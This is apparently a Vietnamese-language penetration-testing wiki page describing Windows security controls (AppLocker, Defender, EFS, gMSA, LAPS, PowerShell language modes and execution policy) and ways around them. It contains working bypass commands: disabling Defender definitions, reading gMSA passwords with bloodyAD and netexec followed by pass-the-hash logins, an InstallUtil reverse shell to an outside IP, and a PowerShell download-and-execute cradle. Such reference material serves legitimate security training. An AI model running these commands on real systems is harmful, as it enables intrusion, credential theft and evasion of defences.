# <span class="translation-source-anchor" id="windows-security-controls"></span>Các biện pháp kiểm soát bảo mật của Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Chính sách AppLocker

Danh sách cho phép ứng dụng là danh sách các ứng dụng phần mềm hoặc tệp thực thi đã được phê duyệt, được phép tồn tại và chạy trên hệ thống. Mục tiêu là bảo vệ môi trường khỏi phần mềm độc hại và phần mềm chưa được phê duyệt, không phù hợp với nhu cầu kinh doanh cụ thể của tổ chức.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) là **giải pháp lập danh sách cho phép ứng dụng** của Microsoft, cung cấp cho quản trị viên hệ thống quyền kiểm soát **những ứng dụng và tệp nào người dùng có thể chạy**. Công cụ này cung cấp **khả năng kiểm soát chi tiết** đối với các tệp thực thi, tập lệnh, tệp cài đặt Windows, DLL, ứng dụng đóng gói và trình cài đặt ứng dụng đóng gói.\
Các tổ chức thường **chặn cmd.exe và PowerShell.exe** cũng như quyền ghi vào một số thư mục, **nhưng tất cả những biện pháp này đều có thể bị vượt qua**.

### <span class="translation-source-anchor" id="check"></span>Kiểm tra

Kiểm tra các tệp/phần mở rộng nằm trong danh sách đen/danh sách cho phép:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Đường dẫn registry này chứa các cấu hình và chính sách do AppLocker áp dụng, giúp bạn xem lại bộ quy tắc hiện đang được thực thi trên hệ thống:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Vượt qua

- Các **thư mục có thể ghi** hữu ích để vượt qua chính sách AppLocker: Nếu AppLocker cho phép chạy bất kỳ thứ gì bên trong `C:\Windows\System32` hoặc `C:\Windows`, bạn có thể sử dụng các **thư mục có thể ghi** để **vượt qua chính sách này**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Các tệp nhị phân [**"LOLBAS's"**](https://lolbas-project.github.io/) thường được **tin cậy** cũng có thể hữu ích để vượt qua AppLocker.
- **Các quy tắc viết sơ sài cũng có thể bị vượt qua**
  - Ví dụ, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, bạn có thể tạo một **`allowed` thư mục có tên** ở bất kỳ đâu và thư mục đó sẽ được cho phép.
  - Các tổ chức cũng thường tập trung vào việc **chặn tệp thực thi `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, nhưng lại quên mất **các vị trí khác** chứa [**tệp thực thi PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), chẳng hạn như `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` hoặc `PowerShell_ISE.exe`.
- **Việc thực thi DLL rất hiếm khi được bật** do có thể làm tăng tải cho hệ thống và cần nhiều thử nghiệm để đảm bảo không có gì bị hỏng. Vì vậy, dùng **DLL làm cửa hậu sẽ giúp vượt qua AppLocker**.
- Bạn có thể dùng [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) hoặc [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) để **thực thi mã Powershell** trong bất kỳ tiến trình nào và vượt qua AppLocker. Để biết thêm thông tin, hãy xem: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Lưu trữ thông tin xác thực

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Trình quản lý tài khoản bảo mật (SAM)

Thông tin xác thực cục bộ nằm trong tệp này; mật khẩu được lưu dưới dạng mã băm.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Cơ quan bảo mật cục bộ (LSA) - LSASS

**Thông tin xác thực** (đã băm) được **lưu** trong **bộ nhớ** của hệ thống con này vì mục đích Đăng nhập một lần (SSO).\
**LSA** quản lý **chính sách bảo mật** cục bộ (chính sách mật khẩu, quyền của người dùng...), **xác thực**, **mã thông báo truy cập**...\
LSA sẽ **kiểm tra** thông tin xác thực được cung cấp trong tệp **SAM** (đối với đăng nhập cục bộ) và **liên lạc** với **bộ điều khiển miền** để xác thực người dùng miền.

**Thông tin xác thực** được **lưu** bên trong **tiến trình LSASS**: vé Kerberos, hàm băm NT và LM, mật khẩu dễ giải mã.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Bí mật LSA

LSA có thể lưu một số thông tin xác thực trên đĩa:

- Mật khẩu của tài khoản máy tính trong Active Directory (khi không thể kết nối với bộ điều khiển miền).
- Mật khẩu của các tài khoản dịch vụ Windows
- Mật khẩu cho các tác vụ đã lên lịch
- Khác (mật khẩu của ứng dụng IIS...)

### NTDS.dit

Đây là cơ sở dữ liệu của Active Directory. Nó chỉ có trên các Bộ điều khiển miền.

## <span class="translation-source-anchor" id="defender"></span>Bộ bảo vệ

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) là phần mềm diệt vi-rút có sẵn trong Windows 10, Windows 11 và các phiên bản Windows Server. Nó **chặn** các công cụ kiểm thử xâm nhập phổ biến như **`WinPEAS`**. Tuy nhiên, vẫn có cách để **vượt qua các biện pháp bảo vệ này**.

### <span class="translation-source-anchor" id="check-1"></span>Kiểm tra

Để kiểm tra **trạng thái** của **Defender** , bạn có thể chạy lệnh ghép ngắn PS **`Get-MpComputerStatus`** (kiểm tra giá trị của **`RealTimeProtectionEnabled`** để biết tính năng này có đang hoạt động hay không):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Để liệt kê thông tin, bạn cũng có thể chạy:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Hệ thống tệp mã hóa (EFS)

EFS bảo vệ tệp bằng cách mã hóa, sử dụng một **khóa đối xứng** gọi là **Khóa mã hóa tệp (FEK)**. Khóa này được mã hóa bằng **khóa công khai** của người dùng và được lưu trong **luồng dữ liệu thay thế** $EFS của tệp đã mã hóa. Khi cần giải mã, **khóa riêng tư** tương ứng của chứng chỉ số của người dùng được dùng để giải mã FEK từ luồng $EFS. Bạn có thể tìm thêm chi tiết [tại đây](https://en.wikipedia.org/wiki/Encrypting_File_System).

**Các tình huống giải mã không do người dùng khởi tạo** bao gồm:

- Khi tệp hoặc thư mục được chuyển sang hệ thống tệp không dùng EFS, chẳng hạn như [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), chúng sẽ tự động được giải mã.
- Các tệp đã mã hóa được gửi qua mạng bằng giao thức SMB/CIFS sẽ được giải mã trước khi truyền.

Phương thức mã hóa này cho phép chủ sở hữu **truy cập minh bạch** vào các tệp đã mã hóa. Tuy nhiên, chỉ thay đổi mật khẩu của chủ sở hữu rồi đăng nhập sẽ không thể giải mã chúng.

**Điểm chính cần ghi nhớ**:

- EFS sử dụng FEK đối xứng, được mã hóa bằng khóa công khai của người dùng.
- Việc giải mã sử dụng khóa riêng tư của người dùng để truy cập FEK.
- Tệp được tự động giải mã trong một số trường hợp cụ thể, chẳng hạn như khi sao chép sang FAT32 hoặc truyền qua mạng.
- Chủ sở hữu có thể truy cập các tệp đã mã hóa mà không cần thực hiện thêm bước nào.

### <span class="translation-source-anchor" id="check-efs-info"></span>Kiểm tra thông tin EFS

Kiểm tra xem **người dùng** đã **sử dụng** **dịch vụ** này chưa bằng cách kiểm tra xem đường dẫn sau có tồn tại hay không:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Kiểm tra **ai** có **quyền truy cập** vào tệp bằng lệnh cipher /c \<file>\
Bạn cũng có thể dùng `cipher /e` và `cipher /d` bên trong một thư mục để **mã hóa** và **giải mã** tất cả các tệp.

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Giải mã tệp EFS

#### <span class="translation-source-anchor" id="being-authority-system"></span>Trở thành Authority System

Cách này yêu cầu **người dùng nạn nhân** phải đang **chạy** một **tiến trình** bên trong máy chủ. Nếu đúng như vậy, bạn có thể dùng các phiên `meterpreter` để mạo danh token của tiến trình do người dùng chạy (`impersonate_token` từ `incognito`). Hoặc bạn có thể chỉ cần `migrate` sang tiến trình của người dùng.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Biết mật khẩu của người dùng

Tài liệu Mimikatz hướng dẫn cách nhập chứng chỉ/vật liệu khóa riêng tư của người dùng và giải mã các tệp được bảo vệ bằng EFS khi biết mật khẩu.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Tài khoản dịch vụ được quản lý theo nhóm (gMSA)

Microsoft phát triển **Tài khoản dịch vụ được quản lý theo nhóm (gMSA)** nhằm đơn giản hóa việc quản lý tài khoản dịch vụ trong cơ sở hạ tầng CNTT. Không giống các tài khoản dịch vụ truyền thống thường bật tùy chọn "**Mật khẩu không bao giờ hết hạn**", gMSA cung cấp giải pháp an toàn và dễ quản lý hơn:

- **Quản lý mật khẩu tự động**: gMSA sử dụng mật khẩu phức tạp dài 240 ký tự, tự động thay đổi theo chính sách miền hoặc máy tính. Quy trình này do Dịch vụ phân phối khóa (KDC) của Microsoft xử lý, loại bỏ nhu cầu cập nhật mật khẩu thủ công.
- **Tăng cường bảo mật**: Các tài khoản này không bị khóa và không thể dùng để đăng nhập tương tác, giúp tăng cường bảo mật.
- **Hỗ trợ nhiều máy chủ**: gMSA có thể được chia sẻ trên nhiều máy chủ, rất phù hợp với các dịch vụ chạy trên nhiều máy chủ.
- **Khả năng chạy tác vụ theo lịch**: Khác với tài khoản dịch vụ được quản lý, gMSA hỗ trợ chạy các tác vụ theo lịch.
- **Quản lý SPN đơn giản hơn**: Hệ thống tự động cập nhật Tên Chủ thể Dịch vụ (SPN) khi thông tin sAMaccount hoặc tên DNS của máy tính thay đổi, giúp đơn giản hóa việc quản lý SPN.

Mật khẩu của gMSA được lưu trong thuộc tính LDAP _**msDS-ManagedPassword**_ và được Bộ điều khiển miền (DC) tự động đặt lại mỗi 30 ngày. Mật khẩu này, một khối dữ liệu đã mã hóa có tên là [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), chỉ quản trị viên được ủy quyền và các máy chủ đã cài đặt gMSA mới có thể truy xuất, qua đó đảm bảo môi trường an toàn. Để truy cập thông tin này, cần có kết nối bảo mật như LDAPS hoặc kết nối phải được xác thực bằng 'Sealing & Secure'.

![Chuyển tiếp xác thực NTLM để truy xuất mật khẩu gMSA](../../images/asd1.png)<sup>[[1]](#references)</sup>

Bạn có thể đọc mật khẩu này bằng [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader):<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**Tìm hiểu thêm trong nghiên cứu gốc đã lưu trữ**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

Nghiên cứu tương tự giải thích cách **tấn công chuyển tiếp NTLM** có thể lấy được **mật khẩu gMSA** khi principal được chuyển tiếp có quyền đọc `msDS-ManagedPassword`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Lạm dụng chuỗi ACL để đọc mật khẩu gMSA được quản lý (GenericAll -> ReadGMSAPassword)

Trong nhiều môi trường, người dùng có ít đặc quyền có thể tiếp cận bí mật của gMSA mà không cần xâm phạm DC bằng cách lạm dụng ACL đối tượng cấu hình sai:<sup>[[3]](#references)</sup>

- Một nhóm mà bạn có thể kiểm soát (ví dụ: thông qua GenericAll/GenericWrite) được cấp quyền `ReadGMSAPassword` đối với một gMSA.
- Bằng cách thêm mình vào nhóm đó, bạn có quyền đọc khối dữ liệu `msDS-ManagedPassword` của gMSA qua LDAP và suy ra thông tin xác thực NTLM có thể sử dụng.

Quy trình điển hình:

1) Dùng BloodHound để tìm đường đi và đánh dấu các principal làm điểm bám của bạn là Owned. Tìm các cạnh như:
   - GroupA có quyền GenericAll đối với GroupB; GroupB có quyền ReadGMSAPassword đối với gMSA

2) Thêm mình vào nhóm trung gian mà bạn kiểm soát (ví dụ bằng bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Đọc mật khẩu gMSA được quản lý qua LDAP và suy ra hàm băm NTLM. NetExec tự động trích xuất `msDS-ManagedPassword` và chuyển đổi thành NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Xác thực bằng gMSA với hàm băm NTLM (không cần mật khẩu dạng văn bản thuần). Nếu tài khoản thuộc nhóm Remote Management Users, WinRM sẽ hoạt động trực tiếp:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- Các thao tác đọc `msDS-ManagedPassword` qua LDAP yêu cầu sealing (ví dụ: LDAPS/ký+seal). Công cụ sẽ tự xử lý việc này.
- gMSA thường được cấp các quyền cục bộ như WinRM; hãy kiểm tra tư cách thành viên nhóm (ví dụ: Remote Management Users) để lên kế hoạch di chuyển ngang.
- Nếu bạn chỉ cần khối dữ liệu để tự tính NTLM, hãy xem cấu trúc MSDS-MANAGEDPASSWORD_BLOB.

Một đường ACL khác là quyền ghi trực tiếp trên đối tượng gMSA. `msDS-GroupMSAMembership` là bộ mô tả bảo mật dùng để xác định principal nào có thể truy xuất mật khẩu được quản lý. GUID lược đồ của thuộc tính này là `888eedd6-ce04-df40-b462-b8a50e41ba38`. ACE `WriteProperty` chính xác trên thuộc tính đó, cấp cho một nhóm mà bạn kiểm soát, có thể là một cách để thay đổi danh sách người đọc; điều này khác với việc đã có tên trong danh sách người đọc. Hãy xác nhận toàn bộ DACL, các ACE từ chối và ACE kế thừa, cũng như quyền hiệu lực trước khi coi đường dẫn này có thể sử dụng được. Thành viên nhóm mới cũng cần làm mới token/phiên trước khi thử đọc mật khẩu.<sup>[[7]](#references)</sup>



## LAPS

**Giải pháp Mật khẩu Quản trị viên Cục bộ (LAPS)**, có thể tải xuống từ [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), cho phép quản lý mật khẩu Quản trị viên cục bộ. Các mật khẩu này được lưu trữ tập trung trong Active Directory, **được tạo ngẫu nhiên**, là duy nhất và **được thay đổi thường xuyên**. Quyền truy cập vào các mật khẩu này được giới hạn thông qua ACL, chỉ dành cho người dùng được ủy quyền. Khi được cấp đủ quyền, bạn có thể đọc mật khẩu quản trị viên cục bộ.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Chế độ ngôn ngữ bị hạn chế của PS

PowerShell [**Chế độ ngôn ngữ bị hạn chế**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **khóa nhiều tính năng** cần thiết để sử dụng PowerShell hiệu quả, chẳng hạn như chặn các đối tượng COM, chỉ cho phép các kiểu .NET được phê duyệt, quy trình làm việc dựa trên XAML, lớp PowerShell và nhiều tính năng khác.

### <span class="translation-source-anchor" id="check-2"></span>**Kiểm tra**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Vượt qua

```bash
#Easy bypass
Powershell -version 2
```

Trên các phiên bản Windows hiện tại, cách vượt qua đó không còn hiệu quả, nhưng bạn có thể dùng [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Để biên dịch, bạn có thể cần** **phải** _**Thêm tham chiếu**_ -> _Duyệt_ ->_Duyệt_ -> thêm `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` và **chuyển dự án sang .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Vượt qua trực tiếp:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell ngược:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Bạn có thể dùng [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) hoặc [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) để **thực thi mã Powershell** trong bất kỳ tiến trình nào và vượt qua chế độ bị hạn chế. Để biết thêm thông tin, hãy xem: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Chính sách thực thi PS

Theo mặc định, chính sách này được đặt thành **bị hạn chế.** Các cách chính để vượt qua chính sách này:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Bạn có thể tìm hiểu thêm [tại đây](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Giao diện Nhà cung cấp Hỗ trợ Bảo mật (SSPI)

Đây là API có thể dùng để xác thực người dùng.

SSPI chọn một giao thức xác thực phù hợp cho hai máy đang giao tiếp, ưu tiên Kerberos khi có thể. Các giao thức này được triển khai bởi các Nhà cung cấp Hỗ trợ Bảo mật (SSP), được cài đặt dưới dạng DLL trên Windows; cả hai bên đều phải hỗ trợ nhà cung cấp được thương lượng.

### <span class="translation-source-anchor" id="main-ssps"></span>Các SSP chính

- **Kerberos**: Lựa chọn ưu tiên
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** và **NTLMv2**: Vì lý do tương thích
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Máy chủ web và LDAP, mật khẩu ở dạng mã băm MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL và TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Được dùng để thương lượng giao thức cần sử dụng (Kerberos hoặc NTLM; mặc định là Kerberos)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Quá trình thương lượng có thể đưa ra nhiều phương thức hoặc chỉ một phương thức.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Kiểm soát Tài khoản Người dùng

[Kiểm soát Tài khoản Người dùng (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) là một tính năng cho phép **hiển thị lời nhắc xác nhận đối với các hoạt động cần quyền nâng cao**.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Chuyển tiếp cho gMSA – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: gMSA thông qua chuỗi quyền để dùng WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – Vượt qua AppLocker và Chế độ Ngôn ngữ Bị Hạn chế của PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 15 cách vượt qua Chính sách Thực thi PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [howto ~ giải mã tệp EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - thuộc tính ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
